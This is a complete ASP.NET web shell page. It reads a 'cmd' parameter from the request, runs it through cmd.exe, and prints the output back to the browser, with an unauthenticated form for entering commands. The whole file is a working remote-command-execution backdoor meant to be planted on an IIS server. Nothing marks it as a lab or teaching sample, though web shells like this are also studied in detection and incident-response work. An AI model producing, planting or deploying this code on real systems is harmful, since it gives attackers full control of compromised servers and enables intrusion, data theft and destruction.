<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
    protected void Page_Load(object sender, EventArgs e)
    {
        if (Request["cmd"] != null)
        {
            Process p = new Process();
            p.StartInfo.FileName = "cmd.exe";
            p.StartInfo.Arguments = "/c " + Request["cmd"];
            p.StartInfo.RedirectStandardOutput = true;
            p.StartInfo.RedirectStandardError = true;
            p.StartInfo.UseShellExecute = false;
            p.Start();
            Response.Write("<pre>" + Server.HtmlEncode(p.StandardOutput.ReadToEnd()) + "</pre>");
            Response.Write("<pre>" + Server.HtmlEncode(p.StandardError.ReadToEnd()) + "</pre>");
        }
    }
</script>
<html><body>
<form method="GET">
    <input type="text" name="cmd" size="80" />
    <input type="submit" value="Run" />
</form>
</body></html>
